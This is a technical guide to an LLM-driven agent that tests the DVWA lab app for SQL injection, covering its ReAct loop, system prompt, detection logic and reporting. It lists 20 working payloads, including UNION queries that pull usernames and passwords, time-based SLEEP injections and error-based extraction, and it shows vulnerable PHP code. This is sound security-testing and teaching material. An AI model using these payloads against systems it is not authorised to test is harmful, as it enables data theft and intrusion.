# Understanding the SQLi Agent
## Complete Technical Guide

## Implementation Update (April 2026)

This guide remains SQLi-focused for theory and examples, but the implementation now supports:

- Dual scan profiles: `sqli` and `xss`
- New payload dataset: `sqli_agent/payloads/xss_payloads.json` (20 payloads)
- New provider option: `openrouter` for API-based open-source models
- CLI support:
  - `python main.py scan -t http://localhost:8080/DVWA/ --vuln-type xss`
  - `python main.py scan -t http://localhost:8080/DVWA/ -p openrouter`
  - `python main.py payloads --vuln-type xss --verbose`

The core architecture and ReAct loop are unchanged; only capability coverage and provider options were extended.

---

## Table of Contents
1. [What is SQL Injection?](#1-what-is-sql-injection)
2. [The 4 SQLi Techniques We Use](#2-the-4-sqli-techniques-we-use)
3. [What is Agentic AI?](#3-what-is-agentic-ai)
4. [How the ReAct Loop Works](#4-how-the-react-loop-works)
5. [System Architecture Explained](#5-system-architecture-explained)
6. [How Each Component Works](#6-how-each-component-works)
7. [The LLM's Role](#7-the-llms-role)
8. [Detection Logic](#8-detection-logic)
9. [OWASP Connection](#9-owasp-connection)
10. [Frequently Asked Questions](#10-frequently-asked-questions)

---

## 1. What is SQL Injection?

### The Basic Concept

SQL Injection (SQLi) is a code injection technique where an attacker inserts malicious SQL code into application queries through user input fields.

### Normal Query vs Attacked Query

**Normal Login Query:**
```sql
SELECT * FROM users WHERE username='admin' AND password='secret123'
```

**Attacked Query (with SQLi payload):**
```sql
SELECT * FROM users WHERE username='' OR '1'='1' --' AND password='anything'
```

The `' OR '1'='1' --` part:
- `'` closes the username string
- `OR '1'='1'` adds a condition that's always TRUE
- `--` comments out the rest of the query (password check)

**Result:** Attacker bypasses authentication and logs in without knowing the password!

### Why is it Dangerous?

| Impact | Example |
|--------|---------|
| **Data Theft** | Extract all usernames, passwords, credit cards |
| **Authentication Bypass** | Login as admin without password |
| **Data Modification** | Change prices, delete records |
| **Server Takeover** | Execute system commands |

---

## 2. The 4 SQLi Techniques We Use

### Technique 1: Boolean-Based Blind SQLi

**How it works:** Inject TRUE/FALSE conditions and observe different responses.

**Example Payloads:**
```
' OR '1'='1        (Always TRUE - shows all data)
' AND '1'='2       (Always FALSE - shows nothing)
```

**Detection Method:**
- Send TRUE condition → Get response A
- Send FALSE condition → Get response B
- If A ≠ B, the application is vulnerable

**Our Payloads:**
```
BOOL-001: ' OR '1'='1
BOOL-002: ' OR '1'='1' --
BOOL-003: 1' OR '1'='1' #
BOOL-004: 1' AND '1'='2
BOOL-005: ' OR 'x'='x
```

---

### Technique 2: Time-Based Blind SQLi

**How it works:** Inject SLEEP commands and measure response time.

**Example Payload:**
```
1' AND SLEEP(5) --
```

**Detection Method:**
- Normal response: ~0.5 seconds
- With SLEEP(5): ~5.5 seconds
- If response takes 5+ seconds longer, it's vulnerable

**Our Payloads:**
```
TIME-001: 1' AND SLEEP(5) --
TIME-002: 1' AND SLEEP(5) #
TIME-003: 1'; WAITFOR DELAY '0:0:5' --    (SQL Server)
TIME-004: 1' AND (SELECT SLEEP(5)) --
TIME-005: 1' OR IF(1=1, SLEEP(5), 0) --
```

**Why this works:**
The database actually executes the SLEEP command, pausing for 5 seconds before returning the response.

---

### Technique 3: Error-Based SQLi

**How it works:** Force the database to throw errors that reveal information.

**Example Payload:**
```
1' AND updatexml(1,concat(0x7e,(SELECT version())),0) --
```

**Detection Method:**
- Look for SQL error messages in response
- Errors often contain: database version, table names, column names

**Our Payloads:**
```
ERR-001: 1' AND updatexml(1,concat(0x7e,(SELECT version())),0) --
ERR-002: 1' AND extractvalue(1,concat(0x7e,(SELECT database()))) --
ERR-003: 1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(database(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --
ERR-004: 1' AND GTID_SUBSET(CONCAT((SELECT database())),1) --
ERR-005: 1'
```

**Error Message Example:**
```
XPATH syntax error: '~10.1.48-MariaDB'
```
This reveals the database version!

---

### Technique 4: Union-Based SQLi

**How it works:** Append a second SELECT query to extract data directly.

**Example Payload:**
```
1' UNION SELECT username, password FROM users --
```

**Detection Method:**
- Injected data appears directly in the response
- Can extract: database name, version, table names, actual data

**Our Payloads:**
```
UNION-001: 1' UNION SELECT null,null --
UNION-002: 1' UNION SELECT version(),database() --
UNION-003: 1' UNION SELECT user(),@@version --
UNION-004: 1' UNION SELECT table_name,null FROM information_schema.tables --
UNION-005: 1' UNION SELECT first_name,password FROM users --
```

**How UNION works:**
```sql
-- Original query
SELECT first_name, surname FROM users WHERE id='1'

-- After injection
SELECT first_name, surname FROM users WHERE id='1'
UNION
SELECT username, password FROM users --'

-- Result: Both queries execute, data from both appears!
```

---

## 3. What is Agentic AI?

### Traditional AI vs Agentic AI

| Traditional AI | Agentic AI |
|----------------|------------|
| Single response | Multiple steps |
| No tool use | Uses external tools |
| Human guides each step | Autonomous decision making |
| Stateless | Maintains context/memory |

### Agentic AI Characteristics

1. **Autonomy** - Makes decisions independently
2. **Tool Use** - Can call external functions (HTTP requests, file operations)
3. **Reasoning** - Thinks through problems step by step
4. **Goal-Oriented** - Works toward completing a task
5. **Adaptive** - Adjusts strategy based on observations

### In Our System

The LLM (Gemini/Groq) acts as the "brain" that:
- Decides which payload to test next
- Analyzes if a vulnerability was found
- Determines confidence levels
- Generates the final report

---

## 4. How the ReAct Loop Works

### What is ReAct?

**ReAct = Reasoning + Acting**

It's a paradigm where the AI alternates between:
1. **Thinking** (Reasoning) - Analyzing the situation
2. **Doing** (Acting) - Taking an action
3. **Observing** - Seeing the result
4. **Repeat**

### The Loop Visualized

```
    +------------------+
    |     THOUGHT      |
    | "I should test   |
    | Boolean payload  |
    | BOOL-001 next"   |
    +--------+---------+
             |
             v
    +--------+---------+
    |      ACTION      |
    | Send HTTP request|
    | with payload:    |
    | ' OR '1'='1      |
    +--------+---------+
             |
             v
    +--------+---------+
    |   OBSERVATION    |
    | Response shows   |
    | multiple users!  |
    | Vulnerable: YES  |
    +--------+---------+
             |
             v
    +--------+---------+
    |     THOUGHT      |
    | "Boolean works!  |
    | Now test TIME-001|
    | payload..."      |
    +--------+---------+
             |
             v
          (repeat)
```

### Real Example from Our System

```
[1/20] Testing BOOLEAN: BOOL-001

THOUGHT: "Testing Boolean-based technique, payload 1 of 5.
          This payload uses OR '1'='1 to bypass WHERE clause."

ACTION:  http_request(
           method="GET",
           path="/vulnerabilities/sqli/",
           params={"id": "' OR '1'='1", "Submit": "Submit"}
         )

OBSERVATION: "Response contains 5 user records:
              admin, Gordon Brown, Hack Me, Pablo Picasso, Bob Smith.
              Normal query returns 1 user. This indicates bypass!"

RESULT:  [+] VULNERABLE (Confidence: 90%)
```

---

## 5. System Architecture Explained

### Layer 1: User Interface

```
+------------------------------------------+
|            USER INTERFACE                 |
|  +----------------+  +----------------+   |
|  |   CLI (main.py)|  |  Web UI (app.py)| |
|  |                |  |                |   |
|  | python main.py |  | streamlit run  |   |
|  | scan -t URL    |  | app.py         |   |
|  +----------------+  +----------------+   |
+------------------------------------------+
```

**What it does:**
- Accepts user input (target URL, options)
- Displays progress in real-time
- Shows final results

---

### Layer 2: Agent Orchestration

```
+------------------------------------------+
|        AGENT ORCHESTRATION                |
|  +------------------------------------+   |
|  |         LangChain Agent            |   |
|  |                                    |   |
|  |  +----------+    +------------+    |   |
|  |  |   LLM    |--->|   Tools    |    |   |
|  |  | (Gemini) |    | (HTTP,etc) |    |   |
|  |  +----------+    +------------+    |   |
|  |        |                           |   |
|  |        v                           |   |
|  |  +----------+                      |   |
|  |  |  Memory  |                      |   |
|  |  | (Context)|                      |   |
|  |  +----------+                      |   |
|  +------------------------------------+   |
+------------------------------------------+
```

**What it does:**
- Coordinates the testing process
- Manages conversation with LLM
- Routes tool calls
- Maintains session state

---

### Layer 3: Toolchain

```
+------------------------------------------+
|            TOOLCHAIN                      |
|  +-------------+  +------------------+    |
|  | HTTP Tool   |  | Response Analyzer|    |
|  | - Send GET  |  | - Detect SQLi    |    |
|  | - Send POST |  | - Extract data   |    |
|  | - Sessions  |  | - Confidence     |    |
|  +-------------+  +------------------+    |
|                                           |
|  +-------------+  +------------------+    |
|  | Payloads    |  | Browser Tool     |    |
|  | - 20 SQLi   |  | - JavaScript     |    |
|  | - 4 types   |  | - Screenshots    |    |
|  +-------------+  +------------------+    |
+------------------------------------------+
```

**What each tool does:**

| Tool | Purpose |
|------|---------|
| HTTP Tool | Sends requests with payloads to target |
| Response Analyzer | Detects SQLi indicators in responses |
| Payloads | Provides the 20 attack payloads |
| Browser Tool | Handles JavaScript-heavy pages |

---

### Layer 4: Reporting

```
+------------------------------------------+
|            REPORTING                      |
|  +-------------+  +------------------+    |
|  | PDF Gen     |  | Visualizations   |    |
|  | - ReportLab |  | - Matplotlib     |    |
|  | - Executive |  | - Bar charts     |    |
|  |   Summary   |  | - Pie charts     |    |
|  +-------------+  +------------------+    |
+------------------------------------------+
```

**What it generates:**
- Professional PDF reports
- Success rate charts
- Technique breakdown graphs
- Detailed findings list

---

## 6. How Each Component Works

### 6.1 Config System (config.py)

```python
# Loads settings from .env file
settings.google_api_key  # Your Gemini API key
settings.groq_api_key    # Your Groq API key
settings.target_url      # http://localhost/DVWA/
settings.llm_provider    # "gemini", "groq", or "auto"
```

**How it works:**
1. Reads `.env` file on startup
2. Validates API keys
3. Provides settings to all components

---

### 6.2 LLM Providers (llm_providers.py)

```python
# Creates LLM instances
llm = get_llm("gemini")  # Google Gemini
llm = get_llm("groq")    # Groq Llama
llm = get_llm()          # Auto-select based on available keys
```

**Provider Details:**

| Provider | Model | Speed | Free Limit |
|----------|-------|-------|------------|
| Gemini | gemini-2.0-flash | Medium | 15 req/min |
| Groq | llama-3.3-70b | Very Fast | 30 req/min |

---

### 6.3 HTTP Tool (http_tool.py)

```python
# How it works internally:

1. Create session → Holds cookies, auth state
2. Login to DVWA → POST /login.php with credentials
3. Set security to Low → POST /security.php
4. Send payload → GET /vulnerabilities/sqli/?id=PAYLOAD
5. Return response → Content, status code, timing
```

**Session Management:**
```
+------------------+
|  HTTP Session    |
+------------------+
| - Cookies        |  ← Maintains login state
| - CSRF Token     |  ← Required by DVWA
| - Base URL       |  ← Target application
| - Timeout: 30s   |  ← For time-based detection
+------------------+
```

---

### 6.4 Response Analyzer (response_analyzer.py)

**Detection Logic:**

```python
def analyze(response, technique, payload):

    # For BOOLEAN-based:
    if technique == "boolean":
        # Check if multiple users returned (bypass indicator)
        if count_users(response) > 1:
            return Vulnerable(confidence=0.9)

    # For TIME-based:
    if technique == "time":
        # Check if response took >5 seconds
        if response_time > 5.0:
            return Vulnerable(confidence=0.95)

    # For ERROR-based:
    if technique == "error":
        # Look for SQL error messages
        if "syntax error" in response or "mysql" in response:
            return Vulnerable(confidence=0.8)

    # For UNION-based:
    if technique == "union":
        # Check for extracted data
        if "version" in response or database_info_found:
            return Vulnerable(confidence=0.9)
```

**Indicators We Look For:**

| Technique | Indicators |
|-----------|------------|
| Boolean | Multiple records, content difference |
| Time | Response delay > 5 seconds |
| Error | "syntax error", "mysql", "mariadb", version strings |
| Union | Database name, version, extracted columns |

---

### 6.5 Payloads (sqli_payloads.json)

**Structure:**
```json
{
  "payloads": {
    "boolean": {
      "description": "Boolean-based blind SQL injection",
      "detection_method": "Compare response content...",
      "payloads": [
        {
          "id": "BOOL-001",
          "payload": "' OR '1'='1",
          "description": "Classic OR-based bypass"
        }
        // ... 4 more
      ]
    },
    "time": { /* 5 payloads */ },
    "error": { /* 5 payloads */ },
    "union": { /* 5 payloads */ }
  }
}
```

---

## 7. The LLM's Role

### What the LLM Does

1. **Understands the Task**
   - Reads the system prompt describing SQLi testing
   - Knows about 4 techniques and 20 payloads

2. **Makes Decisions**
   - Which payload to test next
   - How to interpret responses
   - When to mark as vulnerable

3. **Generates Output**
   - Formats results consistently
   - Creates summary reports
   - Provides confidence scores

### System Prompt (What We Tell the LLM)

```
You are Pentester's Copilot, an autonomous SQL Injection
vulnerability detection agent.

MISSION: Test 20 payloads across 4 techniques (5 each)

TECHNIQUES:
1. Boolean-based - Manipulate WHERE clause logic
2. Time-based - Use SLEEP() function
3. Error-based - Force database errors
4. Union-based - Extract data with UNION SELECT

WORKFLOW:
1. THOUGHT: State technique and payload number
2. ACTION: Send HTTP request with payload
3. OBSERVATION: Analyze response for indicators
4. LOG: Record result with confidence

RULES:
- Test EXACTLY 20 payloads
- Never skip techniques
- No destructive commands (DROP, DELETE)
```

### Why LLM is Better Than Scripts

| Traditional Script | LLM Agent |
|-------------------|-----------|
| Fixed rules | Understands context |
| Can't handle edge cases | Adapts to unusual responses |
| No reasoning about results | Explains findings |
| Brittle | Robust |

---

## 8. Detection Logic

### How We Know It's Vulnerable

**Boolean-Based Detection:**
```
Normal: "User ID: 1, Name: admin"           (1 result)
Attack: "User ID: 1, Name: admin            (5 results!)
         User ID: 2, Name: Gordon Brown
         User ID: 3, Name: Hack Me
         ..."

If results_count > 1 → VULNERABLE
```

**Time-Based Detection:**
```
Normal request:  0.3 seconds
Attack request:  5.4 seconds  (SLEEP(5) worked!)

If response_time > 5.0 → VULNERABLE
```

**Error-Based Detection:**
```
Response contains:
"XPATH syntax error: '~10.1.48-MariaDB'"

If SQL_error_pattern_found → VULNERABLE
```

**Union-Based Detection:**
```
Response contains:
"First name: 10.1.48-MariaDB"
"Surname: dvwa"

If injected_data_appears → VULNERABLE
```

### Confidence Scoring

| Confidence | Meaning |
|------------|---------|
| 90-100% | Definitely vulnerable, clear indicator |
| 70-89% | Likely vulnerable, some indicators |
| 40-69% | Possibly vulnerable, weak indicators |
| 0-39% | Probably not vulnerable |

---

## 9. OWASP Connection

### What is OWASP?

**OWASP = Open Web Application Security Project**

A nonprofit organization that publishes:
- Security guidelines
- Testing methodologies
- Top 10 vulnerability list (updated regularly)

### OWASP Top 10 (2021)

| Rank | Vulnerability |
|------|---------------|
| A01 | Broken Access Control |
| A02 | Cryptographic Failures |
| **A03** | **Injection (SQL, NoSQL, OS, LDAP)** ← Our Focus |
| A04 | Insecure Design |
| A05 | Security Misconfiguration |
| A06 | Vulnerable Components |
| A07 | Authentication Failures |
| A08 | Software Integrity Failures |
| A09 | Logging Failures |
| A10 | Server-Side Request Forgery |

### Why SQL Injection is #3

- **Prevalence:** Found in ~10% of applications
- **Impact:** Can lead to complete data breach
- **Exploitability:** Easy to find and exploit
- **CVSS Score:** 9.8 (Critical)

### Our Tool's OWASP Alignment

```
OWASP Testing Guide Section 4.8.5: SQL Injection Testing

Our Implementation:
✓ Boolean-based blind testing
✓ Time-based blind testing
✓ Error-based testing
✓ UNION-based testing
✓ Automated detection
✓ Report generation
```

---

## 10. Frequently Asked Questions

### Q: Why use an LLM instead of SQLMap?

**A:** Our tool complements tools like SQLMap by:
- Providing reasoning about findings
- Generating human-readable reports
- Being more adaptive to unusual scenarios
- Demonstrating agentic AI concepts

### Q: Is this tool safe to use?

**A:** Only use on:
- Applications you own
- Authorized penetration tests
- Lab environments (like DVWA)

**Never** use on production systems without permission!

### Q: Why did we get 95% success rate?

**A:** DVWA on "Low" security has no input filtering:
```php
// Low security - No protection!
$id = $_GET['id'];
$query = "SELECT * FROM users WHERE id='$id'";
```

Real-world apps have defenses that lower success rates.

### Q: What do the different LLMs do differently?

| Aspect | Gemini | Groq |
|--------|--------|------|
| Speed | Medium | Very Fast |
| Reasoning | Excellent | Good |
| Cost | Free tier | Free tier |
| Best for | Main testing | Quick scans |

### Q: How does the PDF report get generated?

```
1. Collect all results from testing
2. Calculate statistics (success rate, by technique)
3. Generate charts with Matplotlib
4. Build PDF structure with ReportLab
5. Add: Title, summary, charts, findings, recommendations
6. Save to reports/ folder
```

### Q: What happens if the LLM makes a mistake?

The Response Analyzer acts as a safety net:
- Validates LLM's vulnerability claims
- Uses pattern matching as ground truth
- Calculates confidence independently

---

## Quick Reference Card

### The Flow
```
User runs scan
      ↓
Agent loads 20 payloads
      ↓
For each payload:
  ├─ THOUGHT: Plan the test
  ├─ ACTION:  Send HTTP request
  ├─ OBSERVE: Analyze response
  └─ LOG:     Record result
      ↓
Generate PDF report
      ↓
Done!
```

### Key Files
```
main.py              → CLI entry point
sqli_agent.py        → ReAct agent logic
http_tool.py         → Sends requests
response_analyzer.py → Detects vulnerabilities
sqli_payloads.json   → 20 attack payloads
pdf_generator.py     → Creates reports
```

### Commands
```bash
python main.py scan -t http://localhost/DVWA/   # Run scan
python main.py payloads --verbose                # List payloads
python main.py test -t http://localhost/DVWA/    # Test connection
streamlit run app.py                             # Web UI
```

---

*This document explains how the Agentic AI SQLi detection system works. For demo instructions, see DEMO_GUIDE.md*
